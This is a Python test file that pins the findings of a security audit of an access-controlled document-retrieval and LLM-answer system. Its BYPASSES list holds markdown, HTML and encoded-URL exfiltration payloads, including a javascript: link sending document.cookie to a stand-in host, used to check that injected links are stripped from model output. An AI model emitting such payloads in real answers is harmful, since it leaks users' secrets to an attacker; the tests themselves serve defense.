"""Regression tests for the full-system audit (docs/AUDIT.md). Each test names the finding it pins."""

from __future__ import annotations

import random
import string
import time
from collections.abc import Sequence
from typing import Any
from uuid import UUID

import pytest

from core.acl import ADMIN_OBJECT
from core.answer import LINK_REMOVED, sanitize
from core.authz import AuthzUnavailable, InMemoryAuthz, OpenFGAAuthz, validate_tuple
from core.chunking import chunk_text
from core.config import Settings
from core.revocation import RevocationService
from core.services import Services
from core.store import MemoryStore
from core.types import ParsedText, RelTuple, document_object
from tests.conftest import make_settings, memory_services

# ------------------------------------------------------------------ T3: output sanitisation

BYPASSES = [
    "![x](//evil.example/c?d=SECRET)",  # protocol-relative image
    "![a [b] c](https://evil.example/?d=SECRET)",  # nested brackets
    "![x][r]\n\n[r]: https://evil.example/?d=SECRET",  # reference-style image
    "<img src=https://evil.example/?d=SECRET>",  # raw HTML
    "h&#116;tps://evil.example/?d=SECRET",  # HTML entity
    "h&amp;#116;tps://evil.example/?d=SECRET",  # double-encoded entity
    "\uff48\uff54\uff54\uff50\uff53\uff1a\uff0f\uff0fevil.example/?d=SECRET",  # full-width "https://"
    "https:\\\\evil.example\\?d=SECRET",  # backslashes
    "<https://evil.example/?d=SECRET>",  # autolink
    "www.evil.example/?d=SECRET",  # scheme-less
    "[click](javascript:fetch('//evil.example/'+document.cookie))",
    "data:text/html;base64,PHNjcmlwdD4=",
    "HTTPS://EVIL.EXAMPLE/?d=SECRET",
]


@pytest.mark.parametrize("payload", BYPASSES)
def test_sanitize_leaves_no_url(payload: str) -> None:
    """Audit injection-llm#0: the regex sanitizer was bypassable. No URL of any form may survive."""
    out = sanitize(f"The answer is 42.\n{payload}\nSee [S1].")
    lowered = out.lower()
    assert "evil.example" not in lowered or LINK_REMOVED in out
    for marker in ("http", "javascript:", "data:", "//evil", "<img", "<http", "](", "]:"):
        assert marker not in lowered, (payload, out)
    assert "[S1]" in out


def test_sanitize_keeps_ordinary_text() -> None:
    text = "Engineers get 25 days. Ratio 3:1 at 10:30; see [S1] and [S2]. A < B & C."
    assert sanitize(text) == "Engineers get 25 days. Ratio 3:1 at 10:30; see [S1] and [S2]. A &lt; B &amp; C."


def test_sanitize_is_linear_on_hostile_input() -> None:
    """Audit injection-llm#3: no catastrophic backtracking on adversarial model output."""
    hostile = ("[" * 50_000, "](" * 50_000, "a:" * 50_000, "/" * 50_000, "![" + "]" * 50_000, "a" + " " * 50_000)
    for payload in (*hostile, ": " * 50_000, "a " * 50_000, "&amp;" * 20_000):
        start = time.perf_counter()
        sanitize(payload)
        assert time.perf_counter() - start < 1.0, payload[:10]


def test_sanitize_fuzz_never_emits_a_scheme() -> None:
    rng = random.Random(1234)  # noqa: S311 (deterministic fuzz, not crypto)
    alphabet = string.ascii_letters + string.digits + ":/\\.[]()!<>&#;% \n" + "\uff48\uff54\uff50\uff53\uff1a\uff0f"
    seeds = ["http", "https://", "//", "www.", "javascript:", "](", "![", "&#58;", "&#x2f;"]
    for _ in range(2000):
        parts = [rng.choice(seeds) if rng.random() < 0.3 else rng.choice(alphabet) for _ in range(rng.randint(1, 40))]
        out = sanitize("".join(parts)).lower()
        assert "://" not in out
        assert "javascript:" not in out
        assert "](" not in out


# ------------------------------------------------------------------ InMemoryAuthz fidelity (tests#5)


@pytest.mark.parametrize(
    "t",
    [
        RelTuple("user:*", "owner", "document:x"),  # wildcard owner
        RelTuple("user:*", "member", "group:g"),  # wildcard member
        RelTuple("group:g", "viewer", "document:x"),  # group without #member
        RelTuple("user:a", "parent", "document:x"),  # parent must be a folder
        RelTuple("user:a", "editor", "document:x"),  # no such relation
    ],
)
async def test_the_fake_rejects_tuples_the_model_rejects(t: RelTuple) -> None:
    assert not validate_tuple(t)
    with pytest.raises(AuthzUnavailable):
        await InMemoryAuthz().write(writes=[t])


async def test_deep_group_nesting_errors_and_batch_check_fails_closed() -> None:
    authz = InMemoryAuthz()
    chain = [RelTuple(f"group:g{i + 1}#member", "member", f"group:g{i}") for i in range(40)]
    await authz.write(writes=[*chain, RelTuple("user:a", "member", "group:g40")])
    await authz.write(writes=[RelTuple("group:g0#member", "viewer", "document:x")])
    with pytest.raises(AuthzUnavailable):
        await authz.check("user:a", "viewer", "document:x")
    assert await authz.batch_check("a", "viewer", ["document:x"]) == {"document:x": False}


async def test_admin_requires_active() -> None:
    authz = InMemoryAuthz()
    await authz.write(writes=[RelTuple("user:leo", "admin", ADMIN_OBJECT)])
    assert not await authz.check("user:leo", "admin", ADMIN_OBJECT)
    await authz.write(writes=[RelTuple("user:leo", "active", ADMIN_OBJECT)])
    assert await authz.check("user:leo", "admin", ADMIN_OBJECT)


# ------------------------------------------------------------------ OpenFGA client: fail closed, consistency


class _Item:
    def __init__(self, cid: str, allowed: bool, error: Any = None) -> None:
        self.correlation_id, self.allowed, self.error = cid, allowed, error


class _FakeSdk:
    def __init__(self) -> None:
        self.options: list[dict[str, Any]] = []

    async def batch_check(self, body: Any, options: dict[str, Any]) -> Any:
        self.options.append(options)

        class R:
            result: Sequence[_Item] = (_Item("0", True), _Item("1", True, error="boom"))

        return R()

    async def list_objects(self, body: Any, options: dict[str, Any]) -> Any:
        self.options.append(options)

        class R:
            objects = (f"document:{UUID(int=1)}",)

        return R()


def _client_with(fake: _FakeSdk) -> OpenFGAAuthz:
    client = OpenFGAAuthz.__new__(OpenFGAAuthz)
    client._client = fake  # type: ignore[assignment]
    client._list_max = 5000
    return client


async def test_batch_check_per_item_errors_fail_closed_and_use_higher_consistency() -> None:
    """Audit tests#6/#7: a per-item error must deny, and every read must ask for HIGHER_CONSISTENCY."""
    fake = _FakeSdk()
    client = _client_with(fake)
    out = await client.batch_check("a", "viewer", ["document:1", "document:2"])
    assert out == {"document:1": True, "document:2": False}
    await client.list_viewable_documents("a")
    assert all(o.get("consistency") == "HIGHER_CONSISTENCY" for o in fake.options)


# ------------------------------------------------------------------ revocation


async def test_owner_grants_are_revoked_too(services: Services, doc_id: Any) -> None:
    layoff = doc_id("hr/layoff-plan.md")
    await services.revocation.revoke_document("sam", "hana", layoff, check_admin=False)
    obj = document_object(layoff)
    assert RelTuple("user:hana", "owner", obj) not in await services.authz.read_tuples(obj)
    still = await services.authz.check("user:hana", "viewer", obj)
    assert still  # hana is still in the hr group via the folder: reported, not hidden


async def test_revocation_writes_the_override_before_deleting(
    settings: Settings, services: Services, doc_id: Any
) -> None:
    order: list[str] = []
    store, authz = services.store, services.authz

    class S(MemoryStore):
        async def add_override(self, t: RelTuple, actor: str) -> None:
            order.append("override")
            await store.add_override(t, actor)

    class A(InMemoryAuthz):
        async def write(self, *, writes: Sequence[RelTuple] = (), deletes: Sequence[RelTuple] = ()) -> None:
            if deletes:
                order.append("delete")
            await authz.write(writes=writes, deletes=deletes)

        async def read_tuples(self, obj: str) -> set[RelTuple]:
            return await authz.read_tuples(obj)

        async def check(self, subject: str, relation: str, obj: str) -> bool:
            return await authz.check(subject, relation, obj)

    s, a = S(), A()
    s.docs = store.docs  # type: ignore[attr-defined]
    await RevocationService(s, a).revoke_document("sam", "farah", doc_id("hr/salary-bands.md"), check_admin=False)
    assert order.index("override") < order.index("delete")


async def test_a_failed_follow_up_check_is_still_audited(services: Services, doc_id: Any) -> None:
    """Audit authz-model#5: the revoke happened but the event was lost when the check failed."""
    assert isinstance(services.authz, InMemoryAuthz)
    authz = services.authz
    original = authz.check

    async def flaky(subject: str, relation: str, obj: str) -> bool:
        raise AuthzUnavailable("down")

    authz.check = flaky  # type: ignore[method-assign]
    try:
        r = await services.revocation.revoke_document("sam", "farah", doc_id("hr/salary-bands.md"), check_admin=False)
    finally:
        authz.check = original  # type: ignore[method-assign]
    assert r.still_has_access is None
    assert r.access_path == "unknown"
    store = services.store
    assert isinstance(store, MemoryStore)
    assert store.acl_events[-1].still_has_access is None


# ------------------------------------------------------------------ retrieval and audit trail


async def test_vectors_from_another_model_are_never_compared(services: Services) -> None:
    store = services.store
    assert isinstance(store, MemoryStore)
    q = services.embedder.embed_query("salary bands")
    all_docs = [d.id for d in store.docs.values()]
    assert await store.search_candidates(q, 5, all_docs, model=services.embedder.model_name)
    assert await store.search_candidates(q, 5, all_docs, model="some-other-model") == []


async def test_audit_records_every_document_sent_to_the_llm(services: Services) -> None:
    """Audit leak-retrieval#5: only cited documents were recorded, not everything the LLM saw."""
    store = services.store
    assert isinstance(store, MemoryStore)
    result = await services.retriever.retrieve("farah", "salary bands vacation q3", 8)
    await services.answers.answer("farah", "salary bands vacation q3", 8)
    audited = set(store.audit[-1].returned_doc_ids)
    assert audited == {h.document_id for h in result.hits}


def test_postfilter_multiplier_below_two_is_refused() -> None:
    with pytest.raises(ValueError, match="postfilter_initial_multiplier"):
        make_settings(postfilter_initial_multiplier=1)


@pytest.mark.parametrize(
    "overrides",
    [
        {"chunk_target_tokens": 50, "chunk_overlap_tokens": 50},
        {"openfga_timeout_s": 0},
        {"log_level": "LOUD"},
    ],
)
def test_bad_settings_are_refused(overrides: dict[str, object]) -> None:
    with pytest.raises(ValueError, match="validation error"):
        make_settings(**overrides)


def test_settings_errors_do_not_echo_values() -> None:
    with pytest.raises(ValueError, match="AUTH_DEV_SIGNING_KEY") as exc:
        make_settings(auth_dev_signing_key="short-secret-value")
    assert "short-secret-value" not in str(exc.value)


# ------------------------------------------------------------------ chunking and parsing


def test_a_giant_word_is_split_into_bounded_chunks() -> None:
    """Audit sources-parsing#5: one 1 MB 'word' became one chunk."""
    doc = ParsedText(text="x" * 200_000)
    chunks = chunk_text(doc, 50, 10)
    assert len(chunks) > 1
    assert max(len(c.text) for c in chunks) <= 50 * 8 * 2


def test_memory_services_still_work_with_small_chunks() -> None:
    svc = memory_services(make_settings())
    assert svc.ingest.chunk_target == 60
